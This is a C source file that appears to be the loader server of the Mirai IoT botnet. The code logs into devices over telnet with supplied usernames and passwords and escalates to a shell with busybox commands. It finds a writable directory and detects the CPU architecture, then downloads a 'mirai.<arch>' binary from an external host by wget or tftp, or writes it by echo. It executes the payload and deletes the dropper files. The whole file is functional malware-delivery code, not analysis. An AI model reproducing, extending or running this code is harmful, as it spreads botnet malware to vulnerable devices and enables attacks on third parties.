#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <pthread.h>
#include <sys/epoll.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <string.h>
#include <sched.h>
#include <errno.h>
#include <unistd.h>
#include <time.h>
#include "headers/includes.h"
#include "headers/server.h"
#include "headers/telnet_info.h"
#include "headers/connection.h"
#include "headers/binary.h"
#include "headers/util.h"

static void *worker(void *arg);
static void *timeout_thread(void *arg);
static void handle_event(struct server_worker *wrker, struct epoll_event *ev);
static void handle_event_locked(struct server_worker *wrker, struct epoll_event *ev);
static void bind_core(int core);
static void destroy_server_storage(struct server *srv);

struct server *server_create(uint8_t threads, uint8_t addr_len, ipv4_t *addrs, uint32_t max_open,
                             const char *wghip, port_t wghp, const char *thip)
{
    struct server *srv;
    pthread_mutexattr_t mattr;
    uint32_t i;

    if (threads == 0 || threads > MIRAI_LOADER_MAX_WORKERS ||
        addr_len == 0 || addr_len > 16 || addrs == NULL ||
        max_open == 0 || max_open > MIRAI_LOADER_MAX_OPEN_CAP ||
        wghip == NULL || thip == NULL || wghp == 0)
    {
        fprintf(stderr, "Invalid server configuration\n");
        free(addrs);
        return NULL;
    }

    srv = calloc(1, sizeof(*srv));
    if (srv == NULL)
    {
        fprintf(stderr, "Out of memory allocating server\n");
        free(addrs);
        return NULL;
    }

    srv->bind_addrs = addrs;
    srv->bind_addrs_len = addr_len;
    srv->max_open = max_open;
    srv->estab_conns_len = max_open * 2u;
    srv->wget_host_ip = wghip;
    srv->wget_host_port = wghp;
    srv->tftp_host_ip = thip;
    srv->workers_len = threads;

    srv->estab_conns = calloc(srv->estab_conns_len, sizeof(*srv->estab_conns));
    srv->workers = calloc(threads, sizeof(*srv->workers));
    if (srv->estab_conns == NULL || srv->workers == NULL)
    {
        fprintf(stderr, "Failed to allocate server connection/worker tables\n");
        goto fail;
    }

    for (i = 0; i < threads; i++)
        srv->workers[i].efd = -1;

    if (pthread_mutexattr_init(&mattr) != 0)
    {
        fprintf(stderr, "Failed to initialize mutex attributes\n");
        goto fail;
    }
    if (pthread_mutexattr_settype(&mattr, PTHREAD_MUTEX_RECURSIVE) != 0)
    {
        pthread_mutexattr_destroy(&mattr);
        fprintf(stderr, "Failed to configure recursive connection locks\n");
        goto fail;
    }

    for (i = 0; i < srv->estab_conns_len; i++)
    {
        struct connection *conn = calloc(1, sizeof(*conn));

        if (conn == NULL)
        {
            pthread_mutexattr_destroy(&mattr);
            fprintf(stderr, "Failed to allocate connection %u\n", i);
            goto fail;
        }
        conn->fd = -1;
        conn->srv = srv;
        if (pthread_mutex_init(&conn->lock, &mattr) != 0)
        {
            free(conn);
            pthread_mutexattr_destroy(&mattr);
            fprintf(stderr, "Failed to initialize connection lock %u\n", i);
            goto fail;
        }
        srv->estab_conns[i] = conn;
    }
    pthread_mutexattr_destroy(&mattr);

    for (i = 0; i < threads; i++)
    {
        struct server_worker *wrker = &srv->workers[i];

        wrker->srv = srv;
        wrker->thread_id = (uint8_t)i;
        wrker->efd = epoll_create1(EPOLL_CLOEXEC);
        if (wrker->efd == -1)
        {
            fprintf(stderr, "Failed to initialize epoll context (errno=%d)\n", errno);
            goto fail;
        }
    }

    for (i = 0; i < threads; i++)
    {
        if (pthread_create(&srv->workers[i].thread, NULL, worker, &srv->workers[i]) != 0)
        {
            fprintf(stderr, "Failed to start worker thread %u\n", i);
            goto fail;
        }
        srv->workers_started++;
    }

    if (pthread_create(&srv->to_thrd, NULL, timeout_thread, srv) != 0)
    {
        fprintf(stderr, "Failed to start timeout thread\n");
        goto fail;
    }
    srv->timeout_started = TRUE;
    return srv;

fail:
    srv->stopping = 1;
    if (srv->timeout_started)
        pthread_join(srv->to_thrd, NULL);
    for (i = 0; i < srv->workers_started; i++)
        pthread_join(srv->workers[i].thread, NULL);
    destroy_server_storage(srv);
    return NULL;
}

static void destroy_server_storage(struct server *srv)
{
    uint32_t i;

    if (srv == NULL)
        return;

    if (srv->estab_conns != NULL)
    {
        for (i = 0; i < srv->estab_conns_len; i++)
        {
            struct connection *conn = srv->estab_conns[i];

            if (conn != NULL)
            {
                if (conn->fd >= 0)
                    close(conn->fd);
                pthread_mutex_destroy(&conn->lock);
                free(conn);
            }
        }
        free(srv->estab_conns);
    }

    if (srv->workers != NULL)
    {
        for (i = 0; i < srv->workers_len; i++)
        {
            if (srv->workers[i].efd >= 0)
                close(srv->workers[i].efd);
        }
        free(srv->workers);
    }

    free(srv->bind_addrs);
    free(srv);
}

void server_destroy(struct server *srv)
{
    uint8_t i;

    if (srv == NULL)
        return;

    srv->stopping = 1;
    if (srv->timeout_started)
        pthread_join(srv->to_thrd, NULL);
    for (i = 0; i < srv->workers_started; i++)
        pthread_join(srv->workers[i].thread, NULL);
    destroy_server_storage(srv);
}

void server_queue_telnet(struct server *srv, struct telnet_info *info)
{
    if (srv == NULL || info == NULL)
        return;

    while (!srv->stopping && ATOMIC_GET(&srv->curr_open) >= srv->max_open)
        usleep(10000);
    if (srv->stopping)
        return;

    ATOMIC_INC(&srv->curr_open);
    server_telnet_probe(srv, info);
}

void server_telnet_probe(struct server *srv, struct telnet_info *info)
{
    int fd, ret;
    struct sockaddr_in addr;
    struct connection *conn;
    struct epoll_event event;
    struct server_worker *wrker;

    if (srv == NULL || info == NULL)
        return;

    fd = util_socket_and_bind(srv);
    if (fd == -1)
    {
#ifdef DEBUG
        fprintf(stderr, "Failed to open and bind socket\n");
#endif
        ATOMIC_DEC(&srv->curr_open);
        return;
    }

    if ((uint32_t)fd >= srv->estab_conns_len)
    {
#ifdef DEBUG
        fprintf(stderr, "fd %d exceeds connection table (%u)\n", fd, srv->estab_conns_len);
#endif
        close(fd);
        ATOMIC_DEC(&srv->curr_open);
        return;
    }

    wrker = &srv->workers[ATOMIC_ADD(&srv->curr_worker_child, 1u) % srv->workers_len];
    conn = srv->estab_conns[fd];

    pthread_mutex_lock(&conn->lock);
    if (conn->fd != -1 || conn->open)
    {
        pthread_mutex_unlock(&conn->lock);
        close(fd);
        ATOMIC_DEC(&srv->curr_open);
        return;
    }

    memcpy(&conn->info, info, sizeof(conn->info));
    conn->srv = srv;
    conn->fd = fd;
    connection_open(conn);

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = info->addr;
    addr.sin_port = info->port;
    ret = connect(fd, (struct sockaddr *)&addr, sizeof(addr));
    if (ret == -1 && errno != EINPROGRESS)
    {
#ifdef DEBUG
        fprintf(stderr, "connect failed for fd %d (errno=%d)\n", fd, errno);
#endif
        connection_close(conn);
        pthread_mutex_unlock(&conn->lock);
        return;
    }

    event.data.fd = fd;
    event.events = EPOLLOUT;
    if (epoll_ctl(wrker->efd, EPOLL_CTL_ADD, fd, &event) == -1)
    {
#ifdef DEBUG
        fprintf(stderr, "epoll_ctl ADD failed for fd %d (errno=%d)\n", fd, errno);
#endif
        connection_close(conn);
        pthread_mutex_unlock(&conn->lock);
        return;
    }
    pthread_mutex_unlock(&conn->lock);
}

static void bind_core(int core)
{
    pthread_t tid = pthread_self();
    cpu_set_t cpuset;

    if (core < 0 || core >= CPU_SETSIZE)
        return;
    CPU_ZERO(&cpuset);
    CPU_SET(core, &cpuset);
    if (pthread_setaffinity_np(tid, sizeof(cpuset), &cpuset) != 0)
    {
#ifdef DEBUG
        fprintf(stderr, "Failed to bind worker to core %d\n", core);
#endif
    }
}

static void *worker(void *arg)
{
    struct server_worker *wrker = (struct server_worker *)arg;
    struct epoll_event events[128];

    bind_core(wrker->thread_id);

    while (!wrker->srv->stopping)
    {
        int i, n = epoll_wait(wrker->efd, events, 128, 500);

        if (n < 0)
        {
            if (errno == EINTR)
                continue;
            if (wrker->srv->stopping)
                break;
            perror("epoll_wait");
            usleep(10000);
            continue;
        }
        for (i = 0; i < n && !wrker->srv->stopping; i++)
            handle_event(wrker, &events[i]);
    }
    return NULL;
}

static void handle_event(struct server_worker *wrker, struct epoll_event *ev)
{
    struct connection *conn;

    if ((uint32_t)ev->data.fd >= wrker->srv->estab_conns_len)
        return;
    conn = wrker->srv->estab_conns[ev->data.fd];
    if (conn == NULL)
        return;

    pthread_mutex_lock(&conn->lock);
    handle_event_locked(wrker, ev);
    pthread_mutex_unlock(&conn->lock);
}

static void handle_event_locked(struct server_worker *wrker, struct epoll_event *ev)
{
    struct connection *conn = wrker->srv->estab_conns[ev->data.fd];

    /* Ignore stale events for a closed or recycled descriptor table slot. */
    if (conn->fd != ev->data.fd || !conn->open)
        return;

    if (ev->events & EPOLLERR)
    {
#ifdef DEBUG
        fprintf(stderr, "[FD%d] epoll error\n", ev->data.fd);
#endif
        connection_close(conn);
        return;
    }

    if (conn->state_telnet == TELNET_CONNECTING && (ev->events & EPOLLOUT))
    {
        struct epoll_event event;
        int so_error = 0;
        socklen_t len = sizeof(so_error);

        if (getsockopt(conn->fd, SOL_SOCKET, SO_ERROR, &so_error, &len) != 0 || so_error != 0)
        {
#ifdef DEBUG
            fprintf(stderr, "[FD%d] Connect failed (so_error=%d)\n", ev->data.fd, so_error);
#endif
            connection_close(conn);
            return;
        }

        event.data.fd = conn->fd;
        event.events = EPOLLIN | EPOLLET;
        if (epoll_ctl(wrker->efd, EPOLL_CTL_MOD, conn->fd, &event) == -1)
        {
            connection_close(conn);
            return;
        }
        conn->state_telnet = TELNET_READ_IACS;
        conn->timeout = 30;
    }

    if ((ev->events & EPOLLIN) && conn->open)
    {
        conn->last_recv = time(NULL);

        for (;;)
        {
            int ret;
            int consumed = 0;

            if (!conn->open)
                break;
            if (conn->rdbuf_pos >= RDBUF_SIZE)
            {
#ifdef DEBUG
                fprintf(stderr, "[FD%d] receive buffer filled without protocol progress\n", conn->fd);
#endif
                connection_close(conn);
                break;
            }

            ret = recv(conn->fd, conn->rdbuf + conn->rdbuf_pos,
                       (size_t)(RDBUF_SIZE - conn->rdbuf_pos), MSG_NOSIGNAL);
            if (ret < 0)
            {
                if (errno == EINTR)
                    continue;
                if (errno == EAGAIN || errno == EWOULDBLOCK)
                    break;
#ifdef DEBUG
                if (conn->open)
                    fprintf(stderr, "[FD%d] Encountered error %d. Closing\n", conn->fd, errno);
#endif
                connection_close(conn);
                break;
            }
            if (ret == 0)
            {
                connection_close(conn);
                break;
            }

            conn->rdbuf_pos = (uint16_t)(conn->rdbuf_pos + ret);
            conn->rdbuf[conn->rdbuf_pos] = 0;
            conn->last_recv = time(NULL);
#ifdef DEBUG
            printf("TELIN: %.*s\n", ret, conn->rdbuf + conn->rdbuf_pos - ret);
#endif

            while (conn->open)
            {
                switch (conn->state_telnet)
                {
                    case TELNET_READ_IACS:
                        consumed = connection_consume_iacs(conn);
                        if (conn->open)
                        {
                            conn->state_telnet = TELNET_USER_PROMPT;
                            if (consumed == 0)
                                continue;
                        }
                        break;

                    case TELNET_USER_PROMPT:
                        consumed = connection_consume_login_prompt(conn);
                        if (consumed)
                        {
                            util_sockprintf(conn->fd, "%s", conn->info.user);
                            memcpy(conn->output_buffer.data, "\r\n", 3);
                            conn->output_buffer.deadline = time(NULL) + 1;
                            conn->state_telnet = TELNET_PASS_PROMPT;
                        }
                        break;

                    case TELNET_PASS_PROMPT:
                        consumed = connection_consume_password_prompt(conn);
                        if (consumed)
                        {
                            util_sockprintf(conn->fd, "%s", conn->info.pass);
                            memcpy(conn->output_buffer.data, "\r\n", 3);
                            conn->output_buffer.deadline = time(NULL) + 1;
                            conn->state_telnet = TELNET_WAITPASS_PROMPT;
                        }
                        break;

                    case TELNET_WAITPASS_PROMPT:
                        if ((consumed = connection_consume_prompt(conn)) > 0)
                        {
                            util_sockprintf(conn->fd, "enable\r\n");
                            util_sockprintf(conn->fd, "shell\r\n");
                            util_sockprintf(conn->fd, "sh\r\n");
                            conn->state_telnet = TELNET_CHECK_LOGIN;
                        }
                        break;

                    case TELNET_CHECK_LOGIN:
                        if ((consumed = connection_consume_prompt(conn)) > 0)
                        {
                            util_sockprintf(conn->fd, TOKEN_QUERY "\r\n");
                            conn->state_telnet = TELNET_VERIFY_LOGIN;
                        }
                        break;

                    case TELNET_VERIFY_LOGIN:
                        consumed = connection_consume_verify_login(conn);
                        if (consumed)
                        {
                            ATOMIC_INC(&wrker->srv->total_logins);
#ifdef DEBUG
                            printf("[FD%d] Successfully logged in\n", conn->fd);
#endif
                            util_sockprintf(conn->fd, "/bin/busybox ps; " TOKEN_QUERY "\r\n");
                            conn->state_telnet = TELNET_PARSE_PS;
                        }
                        break;

                    case TELNET_PARSE_PS:
                        if ((consumed = connection_consume_psoutput(conn)) > 0)
                        {
                            util_sockprintf(conn->fd, "/bin/busybox cat /proc/mounts; " TOKEN_QUERY "\r\n");
                            conn->state_telnet = TELNET_PARSE_MOUNTS;
                        }
                        break;

                    case TELNET_PARSE_MOUNTS:
                        consumed = connection_consume_mounts(conn);
                        if (consumed)
                            conn->state_telnet = TELNET_READ_WRITEABLE;
                        break;

                    case TELNET_READ_WRITEABLE:
                        consumed = connection_consume_written_dirs(conn);
                        if (consumed)
                        {
                            char quoted_dir[128];

                            if (!conn->open)
                            {
                                consumed = 0;
                                break;
                            }
                            if (!util_shell_quote(conn->info.writedir, quoted_dir, sizeof(quoted_dir)))
                            {
                                connection_close(conn);
                                consumed = 0;
                                break;
                            }
#ifdef DEBUG
                            printf("[FD%d] Found writeable directory: %s/\n", conn->fd, conn->info.writedir);
#endif
                            util_sockprintf(conn->fd, "cd %s/\r\n", quoted_dir);
                            util_sockprintf(conn->fd,
                                            "/bin/busybox cp /bin/echo " FN_BINARY "; >" FN_BINARY
                                            "; /bin/busybox chmod 777 " FN_BINARY "; " TOKEN_QUERY "\r\n");
                            conn->state_telnet = TELNET_COPY_ECHO;
                            conn->timeout = 120;
                        }
                        break;

                    case TELNET_COPY_ECHO:
                        consumed = connection_consume_copy_op(conn);
                        if (consumed)
                        {
#ifdef DEBUG
                            printf("[FD%d] Finished copying /bin/echo to cwd\n", conn->fd);
#endif
                            if (!conn->info.has_arch)
                            {
                                conn->state_telnet = TELNET_DETECT_ARCH;
                                conn->timeout = 120;
                                util_sockprintf(conn->fd, "/bin/busybox cat /bin/echo\r\n");
                                util_sockprintf(conn->fd, TOKEN_QUERY "\r\n");
                            }
                            else
                            {
                                conn->state_telnet = TELNET_UPLOAD_METHODS;
                                conn->timeout = 15;
                                util_sockprintf(conn->fd, "/bin/busybox wget; /bin/busybox tftp; " TOKEN_QUERY "\r\n");
                            }
                        }
                        break;

                    case TELNET_DETECT_ARCH:
                        consumed = connection_consume_arch(conn);
                        if (consumed && conn->open)
                        {
                            conn->timeout = 15;
                            conn->bin = binary_get_by_arch(conn->info.arch);
                            if (conn->bin == NULL)
                            {
#ifdef DEBUG
                                printf("[FD%d] Cannot determine architecture\n", conn->fd);
#endif
                                connection_close(conn);
                            }
                            else if (strcmp(conn->info.arch, "arm") == 0)
                            {
#ifdef DEBUG
                                printf("[FD%d] Determining ARM sub-type\n", conn->fd);
#endif
                                util_sockprintf(conn->fd, "cat /proc/cpuinfo; " TOKEN_QUERY "\r\n");
                                conn->state_telnet = TELNET_ARM_SUBTYPE;
                            }
                            else
                            {
#ifdef DEBUG
                                printf("[FD%d] Detected architecture: '%s'\n", conn->fd, conn->info.arch);
#endif
                                util_sockprintf(conn->fd, "/bin/busybox wget; /bin/busybox tftp; " TOKEN_QUERY "\r\n");
                                conn->state_telnet = TELNET_UPLOAD_METHODS;
                            }
                        }
                        break;

                    case TELNET_ARM_SUBTYPE:
                        if ((consumed = connection_consume_arm_subtype(conn)) > 0)
                        {
                            struct binary *bin = binary_get_by_arch(conn->info.arch);

                            if (bin != NULL)
                                conn->bin = bin;
                            util_sockprintf(conn->fd, "/bin/busybox wget; /bin/busybox tftp; " TOKEN_QUERY "\r\n");
                            conn->state_telnet = TELNET_UPLOAD_METHODS;
                        }
                        break;

                    case TELNET_UPLOAD_METHODS:
                        consumed = connection_consume_upload_methods(conn);
                        if (consumed)
                        {
                            switch (conn->info.upload_method)
                            {
                                case UPLOAD_ECHO:
                                    conn->state_telnet = TELNET_UPLOAD_ECHO;
                                    conn->timeout = 30;
                                    util_sockprintf(conn->fd,
                                                    "/bin/busybox cp " FN_BINARY " " FN_DROPPER "; > " FN_DROPPER
                                                    "; /bin/busybox chmod 777 " FN_DROPPER "; " TOKEN_QUERY "\r\n");
#ifdef DEBUG
                                    printf("echo\n");
#endif
                                    break;

                                case UPLOAD_WGET:
                                    conn->state_telnet = TELNET_UPLOAD_WGET;
                                    conn->timeout = 120;
                                    util_sockprintf(conn->fd,
                                                    "/bin/busybox wget http://%s:%u/bins/mirai.%s -O - > " FN_BINARY
                                                    "; /bin/busybox chmod 777 " FN_BINARY "; " TOKEN_QUERY "\r\n",
                                                    wrker->srv->wget_host_ip, (unsigned int)wrker->srv->wget_host_port,
                                                    conn->info.arch);
#ifdef DEBUG
                                    printf("wget\n");
#endif
                                    break;

                                case UPLOAD_TFTP:
                                    conn->state_telnet = TELNET_UPLOAD_TFTP;
                                    conn->timeout = 120;
                                    util_sockprintf(conn->fd,
                                                    "/bin/busybox tftp -g -l %s -r mirai.%s %s; "
                                                    "/bin/busybox chmod 777 " FN_BINARY "; " TOKEN_QUERY "\r\n",
                                                    FN_BINARY, conn->info.arch, wrker->srv->tftp_host_ip);
#ifdef DEBUG
                                    printf("tftp\n");
#endif
                                    break;
                            }
                        }
                        break;

                    case TELNET_UPLOAD_ECHO:
                        consumed = connection_upload_echo(conn);
                        if (consumed > 0)
                        {
                            conn->state_telnet = TELNET_RUN_BINARY;
                            conn->timeout = 30;
#ifdef DEBUG
                            printf("[FD%d] Finished echo loading!\n", conn->fd);
#endif
                            util_sockprintf(conn->fd, "./%s; ./%s %s.%s; " EXEC_QUERY "\r\n",
                                            FN_DROPPER, FN_BINARY, id_tag, conn->info.arch);
                            ATOMIC_INC(&wrker->srv->total_echoes);
                        }
                        break;

                    case TELNET_UPLOAD_WGET:
                        consumed = connection_upload_wget(conn);
                        if (consumed > 0)
                        {
                            conn->state_telnet = TELNET_RUN_BINARY;
                            conn->timeout = 30;
#ifdef DEBUG
                            printf("[FD%d] Finished wget loading\n", conn->fd);
#endif
                            util_sockprintf(conn->fd, "./" FN_BINARY " %s.%s; " EXEC_QUERY "\r\n",
                                            id_tag, conn->info.arch);
                            ATOMIC_INC(&wrker->srv->total_wgets);
                        }
                        break;

                    case TELNET_UPLOAD_TFTP:
                        consumed = connection_upload_tftp(conn);
                        if (consumed > 0)
                        {
                            conn->state_telnet = TELNET_RUN_BINARY;
                            conn->timeout = 30;
#ifdef DEBUG
                            printf("[FD%d] Finished tftp loading\n", conn->fd);
#endif
                            util_sockprintf(conn->fd, "./" FN_BINARY " %s.%s; " EXEC_QUERY "\r\n",
                                            id_tag, conn->info.arch);
                            ATOMIC_INC(&wrker->srv->total_tftps);
                        }
                        else if (consumed < 0)
                        {
#ifdef DEBUG
                            printf("[FD%d] No permission to TFTP load, falling back to echo!\n", conn->fd);
#endif
                            consumed = -consumed;
                            conn->echo_load_pos = 0;
                            conn->state_telnet = TELNET_UPLOAD_ECHO;
                            conn->info.upload_method = UPLOAD_ECHO;
                            conn->timeout = 30;
                            util_sockprintf(conn->fd,
                                            "/bin/busybox cp " FN_BINARY " " FN_DROPPER "; > " FN_DROPPER
                                            "; /bin/busybox chmod 777 " FN_DROPPER "; " TOKEN_QUERY "\r\n");
                        }
                        break;

                    case TELNET_RUN_BINARY:
                        consumed = connection_verify_payload(conn);
                        if (consumed != 0)
                        {
                            if (consumed > 0)
                            {
                                conn->success = TRUE;
#ifdef DEBUG
                                printf("[FD%d] Successfully ran payload\n", conn->fd);
#endif
                                util_sockprintf(conn->fd, "rm -rf " FN_DROPPER "; > " FN_BINARY "; " TOKEN_QUERY "\r\n");
                                conn->state_telnet = TELNET_CLEANUP;
                                conn->timeout = 10;
                            }
                            else
                            {
                                struct binary *newbin;

                                consumed = -consumed;
#ifdef DEBUG
                                printf("[FD%d] Failed to execute payload\n", conn->fd);
#endif
                                if (!conn->retry_bin && strncmp(conn->info.arch, "arm", 3) == 0)
                                {
                                    conn->echo_load_pos = 0;
                                    strcpy(conn->info.arch, (conn->info.arch[3] == '\0' ? "arm7" : "arm"));
                                    newbin = binary_get_by_arch(conn->info.arch);
                                    if (newbin != NULL)
                                        conn->bin = newbin;
                                    util_sockprintf(conn->fd, "/bin/busybox wget; /bin/busybox tftp; " TOKEN_QUERY "\r\n");
                                    conn->state_telnet = TELNET_UPLOAD_METHODS;
                                    conn->retry_bin = TRUE;
                                }
                                else
                                {
                                    util_sockprintf(conn->fd, "rm -rf " FN_DROPPER "; > " FN_BINARY "; " TOKEN_QUERY "\r\n");
                                    conn->state_telnet = TELNET_CLEANUP;
                                    conn->timeout = 10;
                                }
                            }
                        }
                        break;

                    case TELNET_CLEANUP:
                        if ((consumed = connection_consume_cleanup(conn)) > 0)
                        {
#ifdef DEBUG
                            int tfd = conn->fd;
#endif

                            connection_close(conn);
#ifdef DEBUG
                            printf("[FD%d] Cleaned up files\n", tfd);
#endif
                        }
                        break;

                    default:
                        consumed = 0;
                        break;
                }

                if (!conn->open)
                    break;
                if (consumed <= 0)
                    break;
                if ((uint32_t)consumed > conn->rdbuf_pos)
                {
                    connection_close(conn);
                    break;
                }

                conn->rdbuf_pos = (uint16_t)(conn->rdbuf_pos - consumed);
                if (conn->rdbuf_pos > 0)
                    memmove(conn->rdbuf, conn->rdbuf + consumed, conn->rdbuf_pos);
                conn->rdbuf[conn->rdbuf_pos] = 0;
            }
        }
    }

    if (conn->open && (ev->events & (EPOLLHUP | EPOLLRDHUP)))
        connection_close(conn);
}

static void *timeout_thread(void *arg)
{
    struct server *srv = (struct server *)arg;
    uint32_t i;

    while (!srv->stopping)
    {
        time_t ct = time(NULL);

        for (i = 0; i < srv->estab_conns_len; i++)
        {
            struct connection *conn = srv->estab_conns[i];

            pthread_mutex_lock(&conn->lock);
            if (conn->open && conn->last_recv > 0 && ct - conn->last_recv > conn->timeout)
            {
#ifdef DEBUG
                printf("[FD%d] Timed out\n", conn->fd);
#endif
                if (conn->state_telnet == TELNET_RUN_BINARY && !conn->ctrlc_retry &&
                    strncmp(conn->info.arch, "arm", 3) == 0)
                {
                    struct binary *newbin;

                    conn->last_recv = time(NULL);
                    conn->ctrlc_retry = TRUE;
                    util_sockprintf(conn->fd, "\x03\x1Akill %%1\r\nrm -rf " FN_BINARY " " FN_DROPPER "\r\n");
                    conn->echo_load_pos = 0;
                    strcpy(conn->info.arch, (conn->info.arch[3] == '\0' ? "arm7" : "arm"));
                    newbin = binary_get_by_arch(conn->info.arch);
                    if (newbin != NULL)
                        conn->bin = newbin;
                    util_sockprintf(conn->fd, "/bin/busybox wget; /bin/busybox tftp; " TOKEN_QUERY "\r\n");
                    conn->state_telnet = TELNET_UPLOAD_METHODS;
                    conn->retry_bin = TRUE;
                }
                else
                {
                    connection_close(conn);
                }
            }
            else if (conn->open && conn->output_buffer.deadline != 0 &&
                     time(NULL) >= conn->output_buffer.deadline)
            {
                conn->output_buffer.deadline = 0;
                if (!util_sockprintf(conn->fd, "%s", conn->output_buffer.data))
                    connection_close(conn);
            }
            pthread_mutex_unlock(&conn->lock);
        }

        sleep(1);
    }
    return NULL;
}
